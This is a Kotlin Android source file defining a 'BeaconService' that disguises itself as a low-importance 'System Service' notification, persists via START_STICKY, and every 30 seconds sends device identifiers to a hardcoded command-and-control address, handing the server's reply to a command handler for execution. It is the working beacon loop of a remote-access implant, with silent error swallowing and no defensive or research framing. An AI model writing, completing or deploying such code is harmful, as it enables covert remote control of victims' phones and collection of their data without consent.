package com.example.svc

import android.app.*
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import kotlinx.coroutines.*
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.util.concurrent.TimeUnit

class BeaconService : Service() {
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private val http = OkHttpClient.Builder().connectTimeout(15, TimeUnit.SECONDS).build()
    private val json = "application/json; charset=utf-8".toMediaType()

    private val c2Base = "http://192.168.100.50:8080"
    
    private val deviceId: String by lazy {
        "${Build.MANUFACTURER}-${Build.MODEL}-${Build.SERIAL.hashCode()}"
    }

    override fun onCreate() {
        super.onCreate()
        startForeground(1, buildNotification())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        scope.launch { loop() }
        return START_STICKY
    }

    private suspend fun CoroutineScope.loop() {
        while (isActive) {
            try {
                val body = JSONObject().apply {
                    put("device_id", deviceId)
                    put("model", Build.MODEL)
                }
                val req = Request.Builder().url("$c2Base/beacon").post(body.toString().toRequestBody(json)).build()
                http.newCall(req).execute().use { r ->
                    val resp = r.body?.string() ?: ""
                    CmdHandler(this@BeaconService, http, json, c2Base, deviceId).handle(resp)
                }
            } catch (e: Exception) { }
            delay(30_000)
        }
    }

    private fun buildNotification(): Notification {
        val ch = if (Build.VERSION.SDK_INT >= 26) {
            val c = NotificationChannel("svc", "System", NotificationManager.IMPORTANCE_MIN)
            getSystemService(NotificationManager::class.java).createNotificationChannel(c)
            "svc"
        } else ""
        return NotificationCompat.Builder(this, ch)
            .setContentTitle("System Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.ic_menu_info_details)
            .setOngoing(true).build()
    }

    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() {
        scope.cancel()
        super.onDestroy()
    }
}
